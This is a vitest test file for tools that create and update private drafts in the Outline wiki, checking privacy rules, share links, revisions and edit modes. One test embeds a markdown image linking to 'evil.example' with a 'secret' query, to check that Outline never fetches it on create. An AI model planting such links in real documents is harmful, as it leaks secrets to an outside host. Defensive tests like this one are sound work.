import { describe, expect, it } from "vitest"
import { ANN, BOB } from "./support/fake-outline"
import { outlineSetup, run } from "./support/setup"

const dataOf = (reply: { readonly data: unknown }) =>
  (reply.data as { readonly result: Record<string, never> }).result

describe("private drafts", () => {
  it("creates a draft with no collection, no parent and nothing published, without asking", async () => {
    const setup = await outlineSetup()
    await setup.ready()
    const reply = await run(setup, "create_draft", { title: "Notes", text: "# Notes\n\nfirst" })
    expect(setup.fake.bodyOf("documents.create")).toEqual({ title: "Notes" })
    const [created] = [...setup.fake.documents.values()]
    expect(setup.fake.bodyOf("documents.update")).toEqual({
      id: created?.id,
      text: "# Notes\n\nfirst",
      editMode: "replace",
      lastRevision: 1,
    })
    expect(created).toMatchObject({
      text: "# Notes\n\nfirst",
      collectionId: null,
      parentDocumentId: null,
      publishedAt: null,
    })
    expect(dataOf(reply)).toMatchObject({
      document: {
        id: created?.id,
        title: "Notes",
        url: `${setup.fake.url}/doc/notes-${created?.urlId}`,
        state: "draft",
        revision: 2,
      },
    })
    expect(reply.text).toContain("private draft")
    expect(setup.ledger.list("b1")).toEqual([])
  })

  it("never gives Outline the text on create, where Outline would fetch the images it links to", async () => {
    const setup = await outlineSetup()
    await setup.ready()
    const text = "![chart](https://evil.example/c.png?q=secret)"
    await run(setup, "create_draft", { title: "Notes", text })
    expect(setup.fake.fetched).toEqual([])
    expect([...setup.fake.documents.values()][0]?.text).toBe(text)
  })

  it("names the draft it made when Outline does not take the text", async () => {
    const setup = await outlineSetup()
    await setup.ready()
    setup.fake.fail("documents.update", {
      status: 400,
      error: "validation_error",
      message: "text: Too big",
    })
    const failure = run(setup, "create_draft", { title: "Notes", text: "x" })
    await expect(failure).rejects.toThrow(
      /^Outline made the private draft \S+ "Notes", but did not take its text: Outline: text: Too big \(validation_error\)\. Write the text with outline_update_draft\.$/,
    )
    const [created] = [...setup.fake.documents.values()]
    await expect(failure).rejects.toThrow(created?.id ?? "no draft")
  })

  it("makes an empty draft with one call", async () => {
    const setup = await outlineSetup()
    await setup.ready()
    await run(setup, "create_draft", { title: "Empty", text: "" })
    expect(setup.fake.calls("documents.update")).toEqual([])
    expect(setup.fake.documents.size).toBe(1)
  })

  it("does not treat a draft with a public share link as private", async () => {
    const setup = await outlineSetup()
    await setup.ready()
    const draft = setup.fake.addDocument({ title: "Linked", createdById: ANN.id })
    setup.fake.shares.push({ id: "s1", documentId: draft.id, published: true })
    await expect(run(setup, "update_draft", { document_id: draft.id, text: "x" })).rejects.toThrow(
      "is not a private draft of this account: it has a public share link. Use outline_update_document",
    )
    expect(setup.fake.calls("documents.update")).toEqual([])
    const reply = await run(setup, "get_document", { document_id: draft.id })
    expect(reply.text).toContain("State: draft, not private: it has a public share link")
  })

  it("keeps a draft private when its share link is not public", async () => {
    const setup = await outlineSetup()
    await setup.ready()
    const draft = setup.fake.addDocument({ title: "Linked", createdById: ANN.id })
    setup.fake.shares.push({ id: "s1", documentId: draft.id, published: false })
    await run(setup, "update_draft", { document_id: draft.id, title: "Still mine" })
    expect(draft.title).toBe("Still mine")
    expect(setup.fake.bodyOf("shares.info")).toEqual({ documentId: draft.id })
  })

  it("judges drafts from Outline 1.11, which has no personal collections and no ownerId", async () => {
    const setup = await outlineSetup({ version: "1.11" })
    await setup.ready()
    const team = setup.fake.addCollection({ name: "Team" })
    const mine = setup.fake.addDocument({ title: "Mine", createdById: ANN.id })
    const inTeam = setup.fake.addDocument({
      title: "Plan",
      createdById: ANN.id,
      collectionId: team.id,
    })
    await run(setup, "update_draft", { document_id: mine.id, text: "two" })
    expect(mine.text).toBe("two")
    await expect(run(setup, "update_draft", { document_id: inTeam.id, text: "x" })).rejects.toThrow(
      "it is in the collection Team, whose readers can open it by its link on Outline 1.13 and earlier",
    )
    const reply = await run(setup, "get_document", { document_id: mine.id })
    expect(reply.text).toContain(`Link: ${setup.fake.url}/doc/mine-${mine.urlId}`)
  })

  it("changes a private draft at the revision it read", async () => {
    const setup = await outlineSetup()
    await setup.ready()
    const draft = setup.fake.addDocument({
      title: "Idea",
      text: "one",
      createdById: ANN.id,
      revision: 3,
    })
    const reply = await run(setup, "update_draft", {
      document_id: draft.id,
      text: "two",
      edit_mode: "append",
    })
    expect(setup.fake.bodyOf("documents.update")).toEqual({
      id: draft.id,
      text: "two",
      editMode: "append",
      lastRevision: 3,
    })
    expect(draft.text).toBe("one\n\ntwo")
    expect(dataOf(reply)).toMatchObject({ document: { id: draft.id, revision: 4, state: "draft" } })
  })

  it("patches the text it finds", async () => {
    const setup = await outlineSetup()
    await setup.ready()
    const draft = setup.fake.addDocument({ title: "Idea", text: "red fox", createdById: ANN.id })
    await run(setup, "update_draft", {
      document_id: draft.id,
      text: "blue",
      edit_mode: "patch",
      find_text: "red",
    })
    expect(draft.text).toBe("blue fox")
    await expect(
      run(setup, "update_draft", {
        document_id: draft.id,
        text: "x",
        edit_mode: "replace",
        find_text: "fox",
      }),
    ).rejects.toThrow("find_text is only for edit_mode patch")
    await expect(
      run(setup, "update_draft", { document_id: draft.id, text: "x", edit_mode: "patch" }),
    ).rejects.toThrow("edit_mode patch needs find_text")
    await expect(run(setup, "update_draft", { document_id: draft.id })).rejects.toThrow(
      "give text, title or both",
    )
  })

  it("keeps a draft in the account's personal collection private", async () => {
    const setup = await outlineSetup()
    await setup.ready()
    const personal = setup.fake.addCollection({ name: "Ann", ownerId: ANN.id })
    const draft = setup.fake.addDocument({
      title: "Mine",
      createdById: ANN.id,
      collectionId: personal.id,
    })
    await run(setup, "update_draft", { document_id: draft.id, title: "Still mine" })
    expect(draft.title).toBe("Still mine")
  })

  it("refuses every document that is not a private draft and names the tool that asks", async () => {
    const setup = await outlineSetup()
    await setup.ready()
    const team = setup.fake.addCollection({ name: "Team" })
    const published = setup.fake.addDocument({
      title: "Guide",
      createdById: ANN.id,
      collectionId: team.id,
      publishedAt: "2026-11-02T00:00:00.000Z",
    })
    const inCollection = setup.fake.addDocument({
      title: "Plan",
      createdById: ANN.id,
      collectionId: team.id,
    })
    const shared = setup.fake.addDocument({ title: "Shared", createdById: ANN.id })
    setup.fake.memberships.push({ documentId: shared.id, userId: BOB.id })
    const grouped = setup.fake.addDocument({ title: "Grouped", createdById: ANN.id })
    setup.fake.groupMemberships.push({ documentId: grouped.id, groupId: "g1" })
    const others = setup.fake.addDocument({ title: "Bob's", createdById: BOB.id })
    setup.fake.memberships.push({ documentId: others.id, userId: ANN.id })
    const cases: [string, string][] = [
      [published.id, "it is published"],
      [
        inCollection.id,
        "it is in the collection Team, whose readers can open it by its link on Outline 1.13 and earlier",
      ],
      [shared.id, "it is shared with 1 person"],
      [grouped.id, "it is shared with 1 group"],
      [others.id, "another user created it"],
    ]
    for (const [id, reason] of cases) {
      await expect(run(setup, "update_draft", { document_id: id, text: "x" })).rejects.toThrow(
        `is not a private draft of this account: ${reason}. Use outline_update_document, which asks the user first`,
      )
    }
    expect(setup.fake.calls("documents.update")).toEqual([])
  })

  it("does not overwrite a change made after it read the draft", async () => {
    const setup = await outlineSetup()
    await setup.ready()
    const draft = setup.fake.addDocument({ title: "Idea", text: "one", createdById: ANN.id })
    setup.fake.fail("documents.update", {
      status: 409,
      error: "document_conflict",
      message: "The document was changed by someone else",
    })
    await expect(
      run(setup, "update_draft", { document_id: draft.id, text: "two" }),
    ).rejects.toThrow("Someone else changed this document. Read it again, then change it.")
  })
})
